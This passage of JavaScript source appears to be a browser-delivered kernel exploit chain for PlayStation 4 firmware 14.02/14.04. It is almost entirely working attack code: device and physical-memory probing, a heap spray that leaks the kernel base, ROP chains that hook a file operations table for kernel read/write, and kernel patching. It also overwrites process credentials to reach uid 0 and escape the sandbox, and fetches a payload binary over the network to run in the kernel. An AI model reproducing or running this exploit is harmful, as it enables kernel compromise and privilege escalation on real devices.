      const ok = [], refused = [];
      for (let pi = 0; pi < probes.length; pi++) {
        const pfd = sc(S.open, cstr(probes[pi]).at, 0).i32;
        if (pfd >= 0) { ok.push(probes[pi]); sc(S.close, pfd); }
        else { refused.push(probes[pi] + ":e" + host().errno()); }
      }
      say("[devprobe] OPEN:    " + (ok.length ? ok.join("  ") : "(none)"));
      say("[devprobe] REFUSED: " + refused.slice(0, 10).join("  "));
      if (refused.length > 10) say("[devprobe] REFUSED(cont): " + refused.slice(10).join("  "));
      if (!is1404) {
        say("[preflight] /dev/dipsw refused -- cannot continue until alternative spray is wired in");
        return false;
      }
      if (_kqDevice) {
        say("[preflight] 14.04: using device " + _kqDevice + " for UAF (kqfilter confirmed)");
      } else {
        say("[preflight] 14.04: no kqfilter device found (dipsw_dev missing too) — pipe fallback (spray will likely miss)");
      }
    }
  }
  // --- dmem0 probe DISABLED (ioctls sandbox-blocked, mmap EPERM on all PAs) ---
  if (false) { try {
    say("[dmem] probing /dev/dmem0 ioctl+mmap interface ...");
    const _dmFd = sc(S.open, cstr("/dev/dmem0").at, 2).i32;  // O_RDWR
    if (_dmFd < 0) {
      const _dmFd2 = sc(S.open, cstr("/dev/dmem0").at, 0).i32;
      say("[dmem] O_RDWR refused (e=" + host().errno() + ") O_RDONLY fd=" + _dmFd2);
      if (_dmFd2 >= 0) sc(S.close, _dmFd2);
    } else {
      say("[dmem] fd=" + _dmFd);

      // 1. DIRECT_MEMORY_QUERY 0xc010a406 — struct { paddr:i64, flags:i32, _pad:i32 } (16 bytes)
      //    Query info about physical address. Try paddr=0, paddr=0x1000, paddr=0x200000.
      for (let _qpa = 0; _qpa < 3; _qpa++) {
        const _qpas = [0, 0x1000, 0x200000][_qpa];
        const _dmqb = alloc(0x20); wipe(_dmqb, 0x20);
        _dmqb.dv.setUint32(0, _qpas, true); // paddr lo
        const _dmqrv = sc(S.ioctl, _dmFd, 0xc010a406, _dmqb.at).i32;
        const _qe = host().errno();
        say("[dmem] QUERY(0xc010a406) paddr=0x"+_qpas.toString(16)+" rv="+_dmqrv+" e="+_qe);
        if (_dmqrv === 0) {
          const _q0l = _dmqb.dv.getUint32(0,true), _q0h = _dmqb.dv.getUint32(4,true);
          const _q1l = _dmqb.dv.getUint32(8,true), _q1h = _dmqb.dv.getUint32(12,true);
          say("[dmem] query out: [0]=0x"+_q0h.toString(16)+_q0l.toString(16).padStart(8,"0")
              +" [8]=0x"+_q1h.toString(16)+_q1l.toString(16).padStart(8,"0"));
          break;
        }
        if (_qe !== 22) break; // stop if not EINVAL (ENOTTY etc means bad cmd)
      }

      // 2a. Pipe FIONBIO — baseline: does ioctl work at all from WebProcess?
      //     rv=0 => ioctl syscall is live; dmem0 is specifically blocked
      //     rv=-1 e=22 => ioctl syscall itself is globally blocked/dead
      { const _pp = alloc(16); wipe(_pp, 16);
        const _pprv = sc(S.pipe, _pp.at).i32;  // syscall 42
        if (_pprv === 0) {
          const _pfr = _pp.dv.getInt32(0,true);
          const _fb2 = alloc(4); wipe(_fb2, 4);
          const _p2rv = sc(S.ioctl, _pfr, 0x8004667e, _fb2.at).i32;
          say("[dmem] pipe_FIONBIO rv=" + _p2rv + " e=" + host().errno());
          sc(S.close, _pfr); sc(S.close, _pp.dv.getInt32(4,true));
        } else { say("[dmem] pipe() failed e=" + host().errno()); }
      }
      // 2b. dce FIONBIO — if dce ioctls are reachable when dmem0 is not
      { const _dcFd = sc(S.open, cstr("/dev/dce").at, 0).i32;
        if (_dcFd >= 0) {
          const _fb3 = alloc(4); wipe(_fb3, 4);
          const _dcrv = sc(S.ioctl, _dcFd, 0x8004667e, _fb3.at).i32;
          say("[dmem] dce_FIONBIO rv=" + _dcrv + " e=" + host().errno());
          // also try DIRECT_MEMORY_QUERY on dce just to probe
          const _fb4 = alloc(0x20); wipe(_fb4, 0x20);
          const _dqrv = sc(S.ioctl, _dcFd, 0xc010a406, _fb4.at).i32;
          say("[dmem] dce_QUERY rv=" + _dqrv + " e=" + host().errno());
          sc(S.close, _dcFd);
        } else { say("[dmem] dce open failed e=" + host().errno()); }
      }
      // 2c. dmem0 mmap physAddr scan — mmap returned EPERM(1) not EINVAL(22),
      //     suggesting it's NOT sandbox-blocked; try physical offsets > 0
      //     EPERM = driver rejects that PA (not allocated to us)
      //     valid VA = mapped physical page
      { const _scans = [0, 0x1000, 0x200000, 0x1000000, 0x8000000, 0x40000000];
        for (let _si = 0; _si < _scans.length; _si++) {
          const _soff = _scans[_si];
          const _smm = sc(S.mmap, 0, 0x1000, 1, 1, _dmFd, _soff);
          const _slo = _smm.lo >>> 0, _shi = _smm.hi >>> 0;
          const _se = host().errno();
          say("[dmem] mmap_scan pa=0x"+_soff.toString(16)+" lo=0x"+_slo.toString(16)+" e="+_se);
          if (!(_slo === 0xffffffff && _shi === 0xffffffff)) {
            say("[dmem] *** mmap_scan HIT pa=0x"+_soff.toString(16)+" va=0x"+_shi.toString(16)+_slo.toString(16).padStart(8,"0"));
            // read first 32 bytes and log
            let _rxs = "";
            for (let _ri = 0; _ri < 32; _ri += 4) {
              _rxs += _smm.dv ? "?" : sc.read32(v(_slo,_shi), _ri).toString(16).padStart(8,"0") + " ";
            }
            say("[dmem] data: " + _rxs);
            break; // stop at first success
          }
        }
      }
      // placeholder for original FIONBIO dmem0 test (now known rv=-1 e=22)
      { const _fb = alloc(4); wipe(_fb, 4);
        const _fbrv = sc(S.ioctl, _dmFd, 0x8004667e, _fb.at).i32;
        say("[dmem] dmem_FIONBIO rv=" + _fbrv + " e=" + host().errno()); }

      // 2b. DIRECT_MEMORY_ALLOCATE 0xc028a401 Option A: physAddr output at [0]
      //     [0 ]: physAddr placeholder (output written by kernel on success)
      //     [8 ]: searchStart = 0
      //     [16]: searchEnd   = 0x200000000 (8 GB)
      //     [24]: len         = 2 MB
      //     [32]: memType     (0=WB_ONION 1 2 3=WC_GARLIC)
      let _phLo = 0, _phHi = 0, _dmarv = -1;
      for (let _mt = 0; _mt <= 3; _mt++) {
        const _dmab = alloc(0x40); wipe(_dmab, 0x40);
        // [8] searchStart = 0
        _dmab.dv.setUint32(8,  0, true); _dmab.dv.setUint32(12, 0, true);
        // [16] searchEnd = 0x200000000
        _dmab.dv.setUint32(16, 0, true); _dmab.dv.setUint32(20, 2, true);
        // [24] len = 2 MB
        _dmab.dv.setUint32(24, 0x200000, true); _dmab.dv.setUint32(28, 0, true);
        // [32] memType
        _dmab.dv.setUint32(32, _mt, true);
        const _rv = sc(S.ioctl, _dmFd, 0xc028a401, _dmab.at).i32;
        const _e = host().errno();
        say("[dmem] ALLOC_A memType=" + _mt + " rv=" + _rv + " e=" + _e);
        if (_rv === 0) {
          _dmarv = 0;
          _phLo = _dmab.dv.getUint32(0, true); _phHi = _dmab.dv.getUint32(4, true);
          say("[dmem] phys_A=0x"+_phHi.toString(16)+_phLo.toString(16).padStart(8,"0"));
          break;
        }
      }
      // 2c. Option B: searchStart at [0] overwritten with physAddr on success (+ memType=0)
      if (_dmarv !== 0) {
        for (let _mt = 0; _mt <= 3; _mt++) {
          const _dmab = alloc(0x40); wipe(_dmab, 0x40);
          // [0] searchStart=0 (physAddr written back here on success)
          _dmab.dv.setUint32(0,  0, true); _dmab.dv.setUint32(4,  0, true);
          // [8] searchEnd = 0x200000000
          _dmab.dv.setUint32(8,  0, true); _dmab.dv.setUint32(12, 2, true);
          // [16] len = 2 MB
          _dmab.dv.setUint32(16, 0x200000, true); _dmab.dv.setUint32(20, 0, true);
          // [24] alignment = 2 MB
          _dmab.dv.setUint32(24, 0x200000, true); _dmab.dv.setUint32(28, 0, true);
          // [32] memType
          _dmab.dv.setUint32(32, _mt, true);
          const _rv = sc(S.ioctl, _dmFd, 0xc028a401, _dmab.at).i32;
          const _e = host().errno();
          say("[dmem] ALLOC_B memType=" + _mt + " rv=" + _rv + " e=" + _e);
          if (_rv === 0) {
            _dmarv = 0;
            _phLo = _dmab.dv.getUint32(0, true); _phHi = _dmab.dv.getUint32(4, true);
            say("[dmem] phys_B=0x"+_phHi.toString(16)+_phLo.toString(16).padStart(8,"0"));
            break;
          }
        }
      }
      if (_dmarv === 0) {
        // 3. mmap the allocated physical page
        const _dmmm = sc(S.mmap, 0, 0x200000, 3, 1, _dmFd, v(_phLo, _phHi));
        const _vaLo = _dmmm.lo >>> 0, _vaHi = _dmmm.hi >>> 0;
        say("[dmem] mmap(phys) va=0x"+_vaHi.toString(16)+_vaLo.toString(16).padStart(8,"0")+" e="+host().errno());
        if (!(_vaLo === 0xffffffff && _vaHi === 0xffffffff)) {
          say("[dmem] *** MMAP OK — " + (0x200000>>>10) + " KB physical page at VA");
          const _mpv = sc(S.mprotect, v(_vaLo,_vaHi), 0x200000, 7).i32;
          say("[dmem] mprotect RWX rv=" + _mpv + " e=" + host().errno());
        }
        // release
        const _dmrb = alloc(0x10); wipe(_dmrb, 0x10);
        _dmrb.dv.setUint32(0,_phLo,true); _dmrb.dv.setUint32(4,_phHi,true);
        _dmrb.dv.setUint32(8,0x200000,true);
        sc(S.ioctl, _dmFd, 0xc028a402, _dmrb.at);
      }

      // 4. mmap at physical offset 0 — expect EPERM(1)/ENOMEM(12) if sandbox blocks,
      //    or a VA if physical page 0 is accessible (unexpected on retail)
      const _dm0m = sc(S.mmap, 0, 0x1000, 1, 1, _dmFd, 0);
      say("[dmem] mmap(offset=0,PROT_READ) lo=0x"+(_dm0m.lo>>>0).toString(16)+" e="+host().errno());
      if ((_dm0m.lo>>>0) !== 0xffffffff) {
        let _hx0 = "";
        const _va0 = v(_dm0m.lo>>>0, _dm0m.hi>>>0);
        for (let _bi=0; _bi<16; _bi++) _hx0 += ("0"+(host().p.read1(plus(_va0,_bi))&0xff).toString(16)).slice(-2);
        say("[dmem] phys0_page[0..15]="+_hx0);
      }

      sc(S.close, _dmFd);
      say("[dmem] probe done");
    }
  } catch(e) { say("[dmem] exception: " + e.message); } }

  // --- end APM pre-flight ---

  const shot = shooter(gad);
  const hostPage = plus(libc, HOST.page), hostFree = plus(libc, HOST.free);

  say("[17d] apm-done -- kbase scan starting");
  let kbase = STATE.base;
  if (kbase) {
    say("[1] base " + text(kbase) + ", carried over from this boot");
  } else {
    const win = alloc(TUNE.window + 16);
    wipe(win, TUNE.window + 16);

    const r = shot.take(function (c) {
      c.gad("rcx"); c.num(14); c.gad("shr"); c.gad("shl");
      c.grab(win.at, TUNE.window);
    });

    const at = function (off) { return qAt(win, off); };

    let found = null;
    for (let off = 0; off <= TUNE.window - 0x20; off += 8) {
      const a = at(off);
      if (a.hi === 0xffffffff) {
        const b = at(off + 8), c2 = at(off + 0x10), d = at(off + 0x18);
        if (b.hi === 0xffffffff && c2.hi === 0xffffffff && d.hi === 0xffffffff
            && ((b.low - a.low) >>> 0) === 0x20
            && ((c2.low - a.low) >>> 0) === 0x40
            && ((d.low - a.low) >>> 0) === 0x50) { found = a; break; }
      }
    }

    let voted = null;
    {
      const mark = K.anchor % 0x4000, tally = {};
      for (let off = 0; off <= TUNE.window - 8; off += 8) {
        const a = at(off);
        if (a.hi === 0xffffffff && a.low !== 0xffffffff && a.low % 0x4000 === mark) {
          const b = (a.low - K.anchor) >>> 0;
          if (b % 0x4000 === 0) tally[b] = (tally[b] || 0) + 1;
        }
      }
      let best = null, top = 0, second = 0;
      for (const b in tally) {
        const n = tally[b];
        if (n > top) { second = top; best = Number(b); top = n; }
        else if (n > second) second = n;
      }
      if (best !== null && top > second) voted = v(best + K.anchor, 0xffffffff);
    }

    if (found && voted && !same(found, voted)) {
      say("[1] the two readings disagree: " + text(found) + " against " + text(voted)
          + " -- stopping here");
      return false;
    }
    found = found || voted;
    if (found && ((found.low - K.anchor) >>> 0) % 0x4000 !== 0) {
      const rem = ((found.low - K.anchor) >>> 0) % 0x4000;
      const delta = rem <= 0x2000 ? rem : -(0x4000 - rem);
      const oldA = K.anchor;
      K.anchor += delta;
      say("[1] anchor grid-shifted " + delta + ": 0x" + oldA.toString(16) + " -> 0x" + K.anchor.toString(16));
    }

    say("[1] leak: queue=" + r + " sprays=" + shot.sprayed + " anchor="
        + (found ? text(found) : "missed")
        + ((found && voted && same(found, voted)) ? " (both readings agree)" : ""));
    if (!found) {
      if (r === null && shot.sprayed === 0) {
        say("    no free apm unit left -- why: " + (shot.why || "unknown"));
        say("    if why=clone-refused: /dev/dipsw not available on this fw/boot");
        say("    if why=second/third open refused: dipsw multi-open limit hit (try again)");
      } else {
        say("    the spray did not take");
        STATE.retry = true;
      }
      return false;
    }
    kbase = plus(found, -K.anchor);
    STATE.base = kbase;
    say("    base " + text(kbase));
  }

  {
    const SCAN_WIN = 0x1000;
    const SCAN_PRE = 0x200;
    const scanBuf = alloc(SCAN_WIN + 16);
    wipe(scanBuf, SCAN_WIN + 16);
    const scanRef = alloc(16);
    pokeAt(scanRef, 0, plus(kbase, K.swap_rbp - SCAN_PRE));

    const scanR = shot.take(function (c) {
      c.load_rax(scanRef.at);
      c.grab(scanBuf.at, SCAN_WIN);
    }, 0x400);

    say("[1b] gadget scan: " + (scanR === null ? ("null -- " + shot.why) : ("chain=" + scanR)));

    if (ran(scanR)) {
      const sb = rdbuf(scanBuf.at, SCAN_WIN);
      let hit = -1;
      for (let i = 0; i < SCAN_WIN - 2; i++) {
        if (sb[i] === 0x4E && sb[i + 1] === 0x95 && sb[i + 2] === 0xC3) { hit = i; break; }
      }
      if (hit >= 0) {
        const realRVA = K.swap_rbp - SCAN_PRE + hit;
        const delta = realRVA - K.swap_rbp;
        say("[1b] swap_rbp at scan+" + hit + " rva=0x" + realRVA.toString(16)
            + (delta !== 0 ? (" (shifted " + delta + ")") : " (same)"));
        K.swap_rbp = realRVA;
      } else {
        say("[1b] swap_rbp 4e95c3 not in window -- using original, expect crash");
      }
    } else {
      say("[1b] scan shot missed -- using original K.swap_rbp");
    }
  }

  const kat = function (rva) { return plus(kbase, rva); };

  let probe = -1, node = null;
  for (let i = 0; i < PROBE_NODES.length && probe < 0; i++) {
    probe = sc(S.open, cstr(PROBE_NODES[i]).at, 0).i32;
    if (probe >= 0) node = PROBE_NODES[i];
  }
  if (probe < 0) { say("[2] no device node opened for the probe descriptor"); return false; }

  for (let off = 0; off <= HOST.last - HOST.free - 4; off += 4) {
    if (rd4(plus(hostFree, off)) !== 0) {
      say("[2] the spare room behind libc is occupied -- nothing written");
      return false;
    }
  }
  say("[2] probe fd " + probe + " on " + node + ", " + (HOST.last - HOST.free)
      + " bytes of spare room behind libc");

  let reach = TUNE.entries;
  if (MAPS) {
    for (let i = 0; i < MAPS.length; i++) {
      const a0 = MAPS[i][0], b0 = MAPS[i][1];
      const above = a0.hi < hostPage.hi || (a0.hi === hostPage.hi && a0.low <= hostPage.low);
      const below = hostPage.hi < b0.hi || (hostPage.hi === b0.hi && hostPage.low < b0.low);
      if (above && below) { reach = Math.min(TUNE.entries, i + 2); break; }
    }
  }
  say("[3a] walking " + reach + " of " + TUNE.entries + " entries"
      + (MAPS ? (", " + MAPS.length + " mapped") : ""));

  const note = alloc(128), ftab = alloc(0x100);
  const maps = alloc(TUNE.entries * TUNE.stride + 0x100);
  wipe(note, 128); wipe(ftab, 0x100); wipe(maps, TUNE.entries * TUNE.stride);

  const merged = ((ctx.params && ctx.params.get("shots")) || "3") === "3";

  const walkLoop = function (c) {
    for (let k = 0; k < reach; k++) {
      const src = c.grab(plus(maps.at, k * TUNE.stride), TUNE.stride);
      c.load_rax(c.where(src));
      c.gad("load8");
    }
  };

  const r2 = shot.take(function (c) {
    c.slot(kat(K.swap_rbp));
    c.save_rax(note.at);
    c.slot(kat(K.swap_rbp));
    c.load_rax(note.at);
    c.follow(0);
    c.follow(-0x148);
    c.save_rax(plus(note.at, 8));
    c.gad("load8");
    c.save_rax(plus(note.at, 16));
    c.follow(0x48);
    c.follow(0);
    c.follow(probe * 8);
    c.save_rax(plus(note.at, 40));
    c.gad("load8");
    c.save_rax(plus(note.at, 48));
    c.grab(ftab.at, 0x58);

    if (merged) {
      c.load_rax(plus(note.at, 16));
      c.follow(0x168);
      c.gad("load8");
      walkLoop(c);
    }
  }, merged ? 0x1000 + reach * 0x100 : 0x1000);

  const file = qAt(note, 40), ops = qAt(note, 48);
  say("[3] chain=" + (r2 === null ? ("null -- " + shot.why) : r2) + " file=" + text(file) + " ops=" + text(ops));
  if (!inHeap(file) || !inText(ops)) {
    say("    handles implausible -- nothing written"); STATE.retry = true; return false;
  }

  let sane = 0;
  for (let k = 0; k < 10; k++) if (inText(qAt(ftab, k * 8))) sane++;
  if (sane < 6) { say("    operation table unusable, " + sane + " of 10"); return false; }

  let r2b = -1;
  if (!merged) {
    r2b = shot.take(function (c) {
      c.slot(kat(K.swap_rbp));
      c.save_rax(note.at);
      c.slot(kat(K.swap_rbp));
      c.load_rax(note.at);
      c.follow(0);
      c.follow(-0x148);
      c.gad("load8");
      c.follow(0x168);
      c.gad("load8");
      walkLoop(c);
    }, 0x1000 + reach * 0x100);
    say("[3b] address space walked, chain="
        + (r2b === null ? ("null -- " + shot.why) : r2b));
    if (!ran(r2b)) {
      say("    the chain did not run -- the hole was refilled with a real object");
      STATE.retry = true;
      return false;
    }
  }

  let hit = null, walked = 0;
  for (let k = 0; k < reach; k++) {
    const from = qAt(maps, k * TUNE.stride + 0x20);
    const upto = qAt(maps, k * TUNE.stride + 0x28);
    if (from.low === 0 && from.hi === 0 && upto.low === 0 && upto.hi === 0) break;
    if (upto.hi - from.hi > 0x100) break;
    walked = k + 1;
    const above = from.hi < hostPage.hi || (from.hi === hostPage.hi && from.low <= hostPage.low);
    const below = hostPage.hi < upto.hi || (hostPage.hi === upto.hi && hostPage.low < upto.low);
    if (above && below) { hit = k; break; }
  }
  if (hit === null) { say("[4] no mapping covers the host page, " + walked + " walked"); return false; }
  if (hit === 0) { say("[4] the host page is the first mapping -- cannot address it"); return false; }

  const rights = maps.dv.getUint32(hit * TUNE.stride + 0x5c, true);
  const locked = maps.dv.getUint32(hit * TUNE.stride + 0x88, true);
  const here = qAt(maps, (hit - 1) * TUNE.stride + 0x08);
  const now = rights % 256, ceiling = Math.floor(rights / 256) % 256;

  say("[4] mapping " + hit + " at " + text(here) + " rights=0x" + now.toString(16)
      + " ceiling=0x" + ceiling.toString(16));
  if (locked % 2 === 1 || !inHeap(here) || now === 0 || ceiling === 0
      || Math.floor(now / 4) % 2 !== 1) {
    say("    not the mapping we want -- nothing written"); return false;
  }

  let widened = rights;
  if (Math.floor(widened / 0x200) % 2 === 0) widened += 0x200;

  const wRights = alloc(16); wRights.dv.setUint32(0, widened >>> 0, true);
  const wTable = alloc(16); pokeAt(wTable, 0, ftab.at);
  pokeAt(ftab, 0x18, hostFree);

  const r3 = shot.take(function (c) {
    c.put(plus(here, 0x5c), wRights.at, 4);
    c.put(plus(file, 0x08), wTable.at, 8);
  });
  say("[5] widen and hook: " + (r3 === null ? ("null -- " + shot.why) : r3));
  if (!ran(r3)) { say("    chain did not run -- kernel untouched"); STATE.retry = true; return false; }

  if (sc(S.mprotect, hostPage, 0x1000, 7).i32 !== 0) {
    say("    page did not turn writable -- not calling into it"); return false;
  }
  const boot = unhex(BOOTSTRAP);
  if (K.anchor === 0xe6c30) {
    for (let bi = 0; bi < boot.length - 6; bi++) {
      if (boot[bi] === 0xc6 && boot[bi+1] === 0x81 && boot[bi+3] === 0xaa
          && boot[bi+4] === 0x1f && boot[bi+5] === 0x00 && boot[bi+6] === 0x37) {
        boot[bi+3] = 0xae;
        say("[5b] bootstrap fixup: offset byte at +" + bi + " shifted aa->ae (+0x400)");
      }
    }
  }

  wrbuf(hostFree, boot);
  if (!sameBytes(rdbuf(hostFree, boot.length), boot)) {
    say("    bootstrap did not stick"); return false;
  }

  const m1 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0);
  const before = sc(S.mprotect, v(m1.lo, m1.hi), 0x4000, 7).i32;
  sc(S.ioctl, probe, 0xC0000000 + (8 * 0x10000) + (97 * 0x100) + 1, alloc(64).at);
  const m2 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0);
  const after = sc(S.mprotect, v(m2.lo, m2.hi), 0x4000, 7).i32;

  const k = openRing0(hostFree);
  const thread = (before !== 0 && after === 0) ? k.thread() : null;
  const gated = thread !== null && inHeap(thread);

  if (!(gated && k.write_v(plus(file, 0x08), ops))) {
    const wOld = alloc(16); pokeAt(wOld, 0, ops);
    shot.take(function (c) { c.put(plus(file, 0x08), wOld.at, 8); });
  }
  sc(S.close, probe);

  if (before === 0 || after !== 0) {
    say("[6] kernel unchanged, rwx " + before + " before and " + after + " after -- "
        + shot.fired + " shots used");
    return false;
  }
  say("[6] kernel patched, rwx is open -- " + shot.fired + " shots used");

  if (!gated) { say("[7] the gate did not answer"); return false; }
  const base2 = k.base();
  if (!base2 || !same(base2, kbase)) {
    say("[7] the gate reports " + (base2 ? text(base2) : "nothing")
        + ", the leak said " + text(kbase));
    return false;
  }
  say("[7] gate is live, thread " + text(thread));

  const failOut = function (why) {
    say(why);
    try {
      const p0 = k.read_v(plus(thread, 0x08));
      const f0 = p0 && k.read_v(plus(p0, 0x48));
      const o0 = f0 && k.read_v(f0);
      if (o0 && inHeap(o0)
          && teardown(k, kbase, o0, shot.devs, shot.queues, hostFree))
        say("handles defused after the failure -- this page may close");
      else
        say("the handles are NOT defused -- do not close this page, cold boot instead");
    } catch (e) {
      say("teardown threw: " + ((e && e.message) || e));
    }
    return false;
  };

  // Verify every patch site against the original bytes before writing.
  // On 14.04: offsets verified against kernel-14.04.bin (sha256:02a24fef).
  // On 14.02: offsets from clean-kernel dump. Either all sites recognized, or no patch pass.
  let originalSites = 0, alreadySites = 0;
  for (let i = 0; i < PATCHES.length; i++) {
    const off = PATCHES[i][0];
    const next = unhex(PATCHES[i][1]);
    const orig = unhex(PATCHES[i][3]);
    const need = Math.max(orig.length, next.length);
    const cur = k.read(kat(off), need);
    if (cur && sameBytes(cur.subarray(0, orig.length), orig)) { originalSites++; continue; }
    if (cur && sameBytes(cur.subarray(0, next.length), next)) { alreadySites++; continue; }
    say("[7b] BLOCKED " + PATCHES[i][2] + " at 0x" + off.toString(16)
        + " read=" + (cur ? Array.from(cur).map(x => x.toString(16).padStart(2, "0")).join("") : "unreadable")
        + " expected=" + PATCHES[i][3] + " or " + PATCHES[i][1]);
    return failOut("[7b] kernel signature mismatch (fw=" + (is1404 ? "14.04" : "14.02") + ") -- NO kernel patch pass run");
  }
  say("[7b] kernel patch preflight PASS (" + (is1404 ? "14.04-verified" : "14.02") + "): " + originalSites
      + " original, " + alreadySites + " already matching; no heuristic offsets used");

  if (!k.apply(kbase, PATCHES)) { return failOut("[8] the patch pass did not return"); }
  let done = 0, failed = null;
  for (let i = 0; i < PATCHES.length; i++) {
    const bytes = unhex(PATCHES[i][1]);
    const got = k.read(kat(PATCHES[i][0]), bytes.length);
    if (got && sameBytes(got, bytes)) done++; else failed = failed || PATCHES[i][2];
  }
  say("[8] " + done + " of " + PATCHES.length + " kernel patches in place"
      + (failed ? (" -- first missing: " + failed) : ""));
  if (done < PATCHES.length) { return failOut("     refusing to go on with a half patched kernel"); }

  const proc = k.read_v(plus(thread, 0x08));
  const fdt = proc && k.read_v(plus(proc, 0x48));
  const ofs = fdt && k.read_v(fdt);
  if (!ofs || !inHeap(ofs)) { return failOut("[9] descriptor table unreadable"); }

  const ucred = proc && k.read_v(plus(proc, 0x40));
  if (!ucred || !inHeap(ucred)) { return failOut("[9] no credentials"); }

  const z4 = new Uint8Array([0, 0, 0, 0]);
  const offs = [0x04, 0x08, 0x0c, 0x14];
  for (let i = 0; i < offs.length; i++) k.write(plus(ucred, offs[i]), z4);
  k.write(plus(ucred, 0x10), new Uint8Array([1, 0, 0, 0]));

  const prison0 = k.read_v(kat(K.prison0));
  if (!prison0 || !inText(prison0)) {
    return failOut(
      "[9] prison0 pointer is " + (prison0 ? text(prison0) : "unreadable")
        + " -- not touching credentials",
    );
  }
  k.write_v(plus(ucred, 0x30), prison0);
  const caps = new Uint8Array(16); caps.fill(0xff);
  k.write(plus(ucred, 0x60), caps);

  const rootvnode = k.read_v(kat(K.rootvnode));
  if (!rootvnode || !inHeap(rootvnode)) { return failOut("[9] rootvnode is not set"); }
  k.write_v(plus(fdt, 0x10), rootvnode);
  k.write_v(plus(fdt, 0x18), rootvnode);

  if (sc(S.getuid).i32 !== 0) { return failOut("[9] still not root"); }
  say("[9] jailbroken, uid 0");

  const iface = {
    base: kbase,
    curproc: proc,
    curproc_fd: fdt,
    curproc_ofiles: ofs,
    thread: thread,
    read: function (at, len) {
      const out = new Uint8Array(len);
      let got = 0;
      while (got < len) {
        const n = Math.min(len - got, STAGE_MAX);
        const s = k.read(plus(at, got), n);
        if (!s) return null;
        out.set(s, got); got += n;
      }
      return out;
    },
    write: function (at, bytes) {
      let done2 = 0;
      while (done2 < bytes.length) {
        const n = Math.min(bytes.length - done2, STAGE_MAX);
        if (!k.write(plus(at, done2), bytes.subarray(done2, done2 + n))) return false;
        done2 += n;
      }
      return true;
    },
    read8: function (at) { return k.read_v(at); },
    write8: function (at, q) { return k.write_v(at, q); },
    data_base: kbase,
  };

  iface.devs = shot.devs;
  iface.queues = shot.queues;
  if (ctx.state) ctx.state.afterglow = iface;

  say("[10] kernel interface is live -- " + shot.devs.length + " handles held open");

  iface.defused = teardown(k, kbase, ofs, shot.devs, shot.queues, hostFree);
  say(iface.defused
      ? "handles defused -- this page may close"
      : "the handles are NOT defused -- do not let this page close");

  // Firmware 14.02/14.04 port: do NOT apply the old unvalidated debug-menu
  // RCMgr kernel-code mutations. This feature is not required to initialize HEN.

  /* ---- EXERCISE ps4-hen RAW PAYLOAD, NO BINARY REWRITES ----
     run20: both paths use vorab (pre-fetched blob) -- no second network fetch after escape.
     14.04: hen1404.bin (293532b, GoldHEN 2.4b18.9) pre-fetched before kernel ops.
     14.02: hen1402_184.bin pre-fetched in preflight block above. */
  if (!is1404) {
    const payloadFile = "hen1402_184.bin";
    say("[p] Attempting ps4-hen raw payload (" + payloadFile + ") for fw 14.02");
    try {
      iface.payload = await loadPayload(payloadFile, preflightHen);
    } catch (e) {
      say("[p] Error starting HEN thread: " + (e && e.message));
      iface.payload = false;
    }
    if (!iface.payload) {
      say("[p] HEN thread failed to start; no success reported");
      return false;
    }
    say("[p] HEN thread created; waiting 4s then reading hook sites for verification");
    say("  Kernel patch readback: " + done + "/" + PATCHES.length + " (not semantic validation)");
    say("  THIS IS AN EXPERIMENTAL 14.02 TEST, NOT CONFIRMED SUCCESS");
    (function() {
      var _k = k, _kbase = kbase, _is1404 = is1404;
      setTimeout(function() {
        try {
          verifyHenHooks(_k, _kbase, _is1404);
        } catch (e) {
          say("[hen-beacon] verification threw: " + (e && e.message));
        }
      }, 4000);
    })();
  } else {
    if (preflightHen) {
      say("[p] 14.04: loading hen1404.bin (pre-fetched " + preflightHen.length + "b)");
      try {
        iface.payload = await loadPayload("hen1404.bin", preflightHen);
      } catch (e) {
        say("[p] 14.04 HEN error: " + (e && e.message));
        iface.payload = false;
      }
      if (!iface.payload) {
        say("[p] 14.04 HEN thread did NOT start");
      } else {
        say("[p] 14.04 HEN thread started -- GoldHEN should be active");
        (function() {
          var _k = k, _kbase = kbase, _is1404 = is1404;
          setTimeout(function() {
            try { verifyHenHooks(_k, _kbase, _is1404); }
            catch (e) { say("[hen-beacon] threw: " + (e && e.message)); }
          }, 4000);
        })();
      }
    } else {
      say("[20-noh-p] 14.04: hen1404.bin not available -- kernel escape confirmed if [9] appeared above");
      iface.payload = null;
    }
  }

  return iface;
}

/* ------------------------------------------------------- Payload Loader */

// Synchronous XHR fetch: no await, no yield, no GC window.
// Used for the 14.04 pre-fetch which runs right after PRIMITIVE-OK where
// an async suspension point can crash the page.
//
// NOTE: this WebKit throws NOT_SUPPORTED_ERR if responseType is set on a
// synchronous XHR ("The object does not support the operation or argument").
// So we keep responseType at its default and recover bytes from responseText
// via the classic x-user-defined charset trick.
function fetchBytesSync(url) {
  try {
    const xhr = new XMLHttpRequest();
    xhr.open("GET", url + (url.indexOf("?") < 0 ? "?" : "&") + "_=" + Date.now(), false);
    try { xhr.overrideMimeType("text/plain; charset=x-user-defined"); } catch (e) {}
    xhr.send(null);
    if (xhr.status !== 200) {
      say("[sync] " + url + " HTTP " + xhr.status);
      return null;
    }
    const txt = xhr.responseText;
    if (!txt || !txt.length) {
      say("[sync] " + url + " empty response");
      return null;
    }
    // If x-user-defined was not honored, responseText is decoded (possibly as
    // UTF-8) and its length will not match the byte count. Catch that instead
    // of handing a corrupted payload to the kernel loader.
    const clen = parseInt(xhr.getResponseHeader("Content-Length") || "0", 10);
    if (clen && txt.length !== clen) {
      say("[sync] " + url + " length mismatch " + txt.length + " vs " + clen + " -- refusing");
      return null;
    }
    const out = new Uint8Array(txt.length);
    for (let i = 0; i < txt.length; i++) out[i] = txt.charCodeAt(i) & 0xff;
    return out;
  } catch (e) {
    say("[sync] " + url + " error: " + (e && e.message));
    return null;
  }
}

async function fetchBytes(url, tag) {
  try {
    const r = await fetch(url + (url.indexOf("?") < 0 ? "?" : "&") + "_=" + Date.now());
    if (!r.ok) { say("[" + tag + "] " + url + " HTTP " + r.status); return null; }
    return new Uint8Array(await r.arrayBuffer());
  } catch (e) {
    say("[" + tag + "] " + url + " unreachable: " + (e && e.message));
    return null;
  }
}

async function loadPayload(url, vorab) {
  const c = host();
  let blob = vorab || null;
  if (blob === null) {
    blob = await fetchBytes(url, "p");
    if (blob === null) return false;
  }

  if (!blob.length) { say("[p] " + url + " is empty"); return false; }
  // size guard only on the specific 14.02 build where reference size is known
  if (url === "hen1402_184.bin" && !_is1404 && blob.length !== 764096) {
